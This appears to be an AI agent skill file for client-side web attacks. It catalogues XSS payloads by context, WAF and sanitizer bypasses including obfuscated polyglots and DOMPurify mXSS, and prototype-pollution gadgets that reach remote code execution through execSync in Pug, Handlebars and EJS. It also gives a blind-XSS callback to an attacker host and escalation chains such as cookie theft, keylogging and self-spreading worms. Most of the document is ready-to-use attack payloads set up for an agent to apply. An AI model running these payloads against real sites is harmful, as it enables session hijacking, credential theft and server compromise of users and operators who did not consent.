---
name: xss-client
author: Bulletdev
description: Cross-site scripting (reflected, stored, DOM-based), prototype pollution, DOM sink detection and JS endpoint analysis from AnarCry knowledge base.
---

# XSS and Client-Side Attacks

Comprehensive skill for identifying and exploiting client-side vulnerabilities: XSS (reflected, stored, DOM-based, blind), prototype pollution, dangerous DOM sinks, and JavaScript endpoint exposure. Covers filter evasion, WAF bypass payloads, framework-specific attacks, and escalation chains.

Use this skill when: input is reflected in HTML responses, JavaScript bundles contain dangerous sinks, the target is a SPA (React, Angular, Vue, Next.js, Nuxt), or you need to bypass client-side protections.

> Deep reference files are in `references/` - read them for full payload lists, CVE details, and false positive indicators.

---

## 1. Cross-Site Scripting (XSS)

### 1.1 Types

| Type | Description | Detection signal |
|------|-------------|-----------------|
| **Reflected** | Payload in request is returned in the response | Input echoed in HTML without encoding |
| **Stored** | Payload persists (comment, profile, ticket) and hits other users | User-controlled data rendered from DB |
| **DOM-based** | Sink in JS processes attacker-controlled source | `innerHTML`, `eval`, `document.write` with URL/hash input |
| **Blind** | Payload fires in admin panel/logs, no visible reflection | Use out-of-band callback (`<script src=//attacker/x.js>`) |

### 1.2 Context-Specific Payloads

**HTML context** (`<div>INJECTION</div>`):

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(document.domain)>
<svg onload=alert(document.domain)>
<details open ontoggle=alert(1)>
<video><source onerror=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
```

**Attribute context** (`value="INJECTION"`):

```html
"><script>alert(1)</script>
" autofocus onfocus=alert(1) x="
' onmouseover='alert(1)
'><img src=x onerror=alert(1)>
```

**JavaScript context** (`var x='INJECTION'`):

```javascript
'-alert(1)-'
';alert(1)//
\';alert(1)//
</script><script>alert(1)</script>
```

**URL context** (`href="INJECTION"`):

```html
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

### 1.3 WAF Bypass Techniques

**Case mutation and tag breaking:**

```html
<ScRiPt>alert(1)</sCrIpT>
<img/src=x/onerror=alert(1)>
<svg/onload=alert(1)>
```

**Encoding chains:**

```html
%3Cscript%3Ealert(1)%3C/script%3E          (URL encode)
%253Cscript%253Ealert(1)%253C/script%253E    (double encode)
&#60;script&#62;alert(1)&#60;/script&#62;    (HTML decimal)
&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e (HTML hex)
<script>alert(1)</script> (Unicode)
```

**No parentheses/spaces:**

```html
<img src=x onerror=alert`1`>
<svg onload=alert&lpar;1&rpar;>
```

**Alternative tags (bypass onclick/onerror/onload filters):**

```text
onpointerrawupdate, onauxclick, onformdata, onbeforetoggle
onpointerenter, ontoggle, onpointerover, onsecuritypolicyviolation
onanimationend, ontransitionend, onwheel, ongotpointercapture
```

**Advanced WAF bypass:**

```html
<!-- Constructor obfuscation via octal escape -->
<svg onload="[]['\146\151\154\164\145\162']['\143\157\156\163\164\162\165\143\164\157\162']('\141\154\145\162\164\50\61\51')()">

<!-- Dynamic import -->
<Img Src=//X55.is OnLoad%0C=import(Src)>

<!-- Reflect.get (keyword filter bypass) -->
<a/href="javascript:Reflect.get(frames,'ale'+'rt')(Reflect.get(document,'coo'+'kie'))">Click

<!-- window.valueOf trick -->
<Script>window.valueOf=alert;window%2B1</Script>

<!-- decodeURIComponent chain -->
<div onpointerover="[][decodeURIComponent('%63%6F%6E%73%74%72%75%63%74%6F%72')][decodeURIComponent('%63%6F%6E%73%74%72%75%63%74%6F%72')](decodeURIComponent('%61%6C%65%72%74%28%64%6F%63%75%6D%65%6E%74%2E%64%6F%6D%61%69%6E%29'))()">
```

**Polyglot (multi-context):**

```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

**CSP bypass via JSONP/Angular:**

```html
<script src="/api/jsonp?callback=alert"></script>
```

### 1.4 Framework Template Injection

**AngularJS sandbox bypass:**

```json
{{constructor.constructor('alert(1)')()}}
{{'a'.constructor.prototype.charAt=[].join;$eval('x=alert(1)');}}
{{$on.constructor('alert(1)')()}}
```

**Vue.js:**

```json
{{$eval.constructor('alert(1)')()}}
```

### 1.5 Hunting Methodology

1. **Identify entry points** - input fields, URL params, fragments (`#`), pathnames, headers reflected in response
2. **Inject canary** - unique string like `xsstestABC123` in each entry point, check if it appears in page source
3. **Determine reflection context** - HTML body, attribute, script block, URL, or JSON
4. **Close preceding tags** - if inside `<img>`, close with `"/>` before opening `<script>`
5. **Progressive payloads** - start generic, escalate to polyglot if filters block
6. **Confirm execution** - must trigger alert/redirect; without confirmed execution the finding is potential only
7. **Blind XSS** - for inputs that don't reflect (logs, admin panels), use OOB callback payloads
8. **Bypass protections** - try case mutation, encoding, alternative tags, scheme tricks

### 1.6 False Positive Indicators

- Reflection in JSON/RSC flight data (unicode-escaped, not rendered as HTML)
- HTTP 404 error pages reflecting URL params (not a valid attack surface)
- Content-Type is `application/json` or `text/plain` (browser won't render as HTML)
- Framework with autoescape (React JSX, Angular, Vue) - only `dangerouslySetInnerHTML`/`v-html` are exploitable
- Restrictive CSP with nonce/strict-dynamic blocks inline scripts
- Canary present but `<`/`>` are encoded in output

---

## 2. DOM Sink Detection

### 2.1 Dangerous Sinks

| Sink | Risk | Safe alternative |
|------|------|-----------------|
| `element.innerHTML` / `outerHTML` | Injects parsed HTML | `textContent` |
| `eval()` / `Function()` | Executes arbitrary code | `JSON.parse()` |
| `document.write()` | Rewrites page content | DOM API |
| `setTimeout(string)` / `setInterval(string)` | Code execution | Pass function reference |
| `location.href =` / `location.assign()` | Navigates to attacker URL | Validate URL scheme |
| `jQuery.html()` / `.append()` | Parses and injects HTML | `.text()` |

### 2.2 Attacker-Controlled Sources

```javascript
location.hash          # Not sent to server
location.search        # ?param=payload
location.pathname      # /path/payload
document.referrer      # Referer header
window.name            # Persistent across navigations
postMessage            # Cross-origin messages
localStorage           # If attacker controlled it previously
```

### 2.3 Sink-Specific Payloads

**innerHTML/outerHTML:**

```html
#<img src=x onerror=alert(document.domain)>
?q=<svg/onload=alert(1)>
```

**eval/Function:**

```javascript
#alert(document.cookie)
?input=');alert(1)//
```

**location sinks:**

```javascript
?next=javascript:alert(document.domain)
?redirect=//attacker.com
```

**jQuery selector injection:**

```html
#<img src=x onerror=alert(1)>
```

**postMessage:**

```javascript
// From attacker page:
targetWindow.postMessage('<img src=x onerror=alert(1)>', '*')
```

### 2.4 DOMPurify Bypasses

```html
<!-- mXSS (CVE-2024-47875, DOMPurify < 2.5.0 / < 3.1.3) -->
<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>

<!-- Nesting depth bypass (CVE-2024-45801) -->
<!-- Deeply nested payloads exceeding depth check -->
```

### 2.5 Methodology

1. Download all JS bundles (including lazy-loaded chunks)
2. Grep for dangerous sinks: `innerHTML`, `outerHTML`, `document.write`, `eval`, `Function(`, `$.html(`
3. Trace data flow: does any attacker-controlled source reach the sink without sanitization?
4. Filter false positives: sinks fed by static/hardcoded strings are not exploitable
5. Check if sink is within ~500 chars of a data source indicator (`fetch`, `location`, `URL`, `searchParams`)
6. Build PoC URL with payload in hash/search
7. Test with CSP disabled first, then with CSP active
8. Check for source maps (`.map` files) to ease taint tracking

---

## 3. Prototype Pollution

### 3.1 Overview

Injecting properties into `Object.prototype` via `__proto__` or `constructor.prototype` modifies behavior of all objects in the application. Affects both client-side (browser) and server-side (Node.js).

### 3.2 Detection Payloads

**Query params (client-side):**

```python
?__proto__[ppcanary]=polluted
?constructor.prototype.ppcanary=polluted
?__proto__[constructor][prototype][ppcanary]=polluted
```

**JSON body (server-side):**

```json
{"__proto__": {"ppcanary": "polluted"}}
{"constructor": {"prototype": {"ppcanary": "polluted"}}}
```

If `ppcanary` appears in unrelated objects in the response, pollution is confirmed.

### 3.3 Escalation

**Auth bypass:**

```json
{"__proto__": {"isAdmin": true}}
{"__proto__": {"role": "admin"}}
{"__proto__": {"authenticated": true}}
```

**RCE via template engine gadgets:**

```json
// Pug:
{"__proto__": {"block": {"type": "Text", "val": "require('child_process').execSync('id')"}}}
// Handlebars:
{"__proto__": {"pendingContent": "require('child_process').execSync('id')"}}
// EJS:
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');s"}}
```

**XSS via client-side gadgets:**

```html
?__proto__[innerHTML]=<img/src/onerror=alert(1)>
```

**DoS:**

```json
{"__proto__": {"toString": null}}
{"__proto__": {"valueOf": null}}
```

### 3.4 Vulnerable Libraries

- `lodash.merge()` / `lodash.defaultsDeep()` (CVE-2019-10744)
- `jQuery.extend(true, ...)` (deep copy)
- `hoek.merge()` / `hoek.applyToDefaults()`
- `qs` < 6.10 (allows `__proto__` by default)
- Custom deep-copy/merge without `__proto__` filtering

### 3.5 Indicators

- Stack: Node.js/Express (`X-Powered-By: Express`), `_next/`, `__nuxt/`
- Libraries using deep merge visible in bundles
- JSON responses reflecting injected properties
- TypeError errors after `__proto__` injection

---

## 4. JavaScript Endpoint Exposure

### 4.1 What to Extract

| Pattern | Example | Risk |
|---------|---------|------|
| `fetch()` calls | `/api/admin/users` | Undocumented admin endpoints |
| `axios` calls | `/api/internal/config` | Internal endpoints without auth |
| tRPC hooks | `admin.deleteUser.useMutation` | Direct procedure invocation |
| Server Action hashes | `createServerReference("abc123", "deleteAccount")` | Direct action invocation |
| Upload slugs | `startUpload("imageUploader")` | Unrestricted file upload |
| SPA routes | `{path: '/admin/debug', component: Debug}` | Hidden pages/features |
| Source maps | `bundle.js.map` | Full source code reconstruction |

### 4.2 Extraction Commands

```bash
# Extract fetch/axios paths from JS bundles
grep -oE 'fetch\(["'"'"'`][^"'"'"'`]+["'"'"'`]' bundle.js
grep -oE '/api/[a-zA-Z0-9/_-]+' bundle.js

# Extract tRPC procedures
grep -oE '\w+\.\w+\.(useQuery|useMutation)' bundle.js

# Extract NEXT_PUBLIC env vars
grep -oE 'NEXT_PUBLIC_[A-Z_]+' bundle.js

# Extract all URLs
grep -oE 'https?://[a-zA-Z0-9._/-]+' bundle.js | sort -u

# LinkFinder-style pattern
grep -oE '["'"'"'](\/[a-zA-Z0-9_?&=\/\-#.]*?)["'"'"']' bundle.js | sort -u | grep '/api\|/v[0-9]\|/admin\|/internal'

# Check for source maps
curl -sI https://target/static/js/main.js | grep -i sourcemap
curl -s https://target/static/js/main.js.map -o /dev/null -w "%{http_code}"
```

### 4.3 Escalation from Discovered Endpoints

1. **IDOR** - endpoints like `/api/users/{id}/profile` - substitute IDs to test horizontal/vertical access
2. **Admin without auth** - `/api/admin/*`, `/api/internal/*` - test direct access without credentials
3. **tRPC direct invocation** - POST `/trpc/admin.deleteUser?batch=1` bypasses UI controls
4. **Server Action direct call** - POST with `Next-Action: <hash>` header bypasses UI
5. **Source map exploitation** - reconstruct original source with `sourcemapper` or `unwebpack-sourcemap`
6. **GraphQL introspection** - if `/graphql` found, test `{__schema{types{name,fields{name}}}}`

---

## 5. XSS Escalation Chains

XSS is rarely the end goal - it is the initial vector for higher-impact attacks:

| Chain | Technique | Impact |
|-------|-----------|--------|
| **Account takeover** | Steal `document.cookie` or `localStorage` tokens | Session hijack |
| **CSRF bypass** | Read CSRF tokens from DOM, submit authenticated requests | Unauthorized actions |
| **Phishing** | Replace page content with fake login form on trusted domain | Credential theft |
| **Keylogging** | `addEventListener('keydown', ...)` exfiltrates keystrokes | Data theft |
| **Pivot to RCE** | Stored XSS in admin logs triggers in admin context | Shell upload, user creation |
| **OAuth token theft** | XSS + Open Redirect chains to steal OAuth callback tokens | Full account compromise |
| **Worm** | Self-replicating stored XSS compromises all viewers | Mass compromise |

---

## 6. Common Target Parameters

**XSS-prone params:** `q`, `s`, `search`, `query`, `name`, `message`, `comment`, `content`, `title`, `description`, `url`, `redirect`, `next`, `callback`, `lang`, `theme`, `error`, `email`

**XSS-prone paths:** `/search`, `/login`, `/profile`, `/comments`, `/messages`, `/upload`, `/error`, `/redirect`, `/api/*`, `/admin`, `/support`

**Signals:** input reflected without encoding, `innerHTML`/`document.write` in JS, `eval` usage, `postMessage` without origin validation, absent or permissive CSP, `text/html` Content-Type for user input

---

## References

- `references/xss.md` - Full XSS knowledge base with all payloads, CVEs, polyglots, and hunting methodology
- `references/dom_sink_detection.md` - DOM sink catalog, source-to-sink flows, DOMPurify bypasses
- `references/prototype_pollution.md` - Prototype pollution detection, escalation gadgets, vulnerable libraries
- `references/js_endpoint_exposure.md` - JS bundle analysis, endpoint extraction, source map exploitation
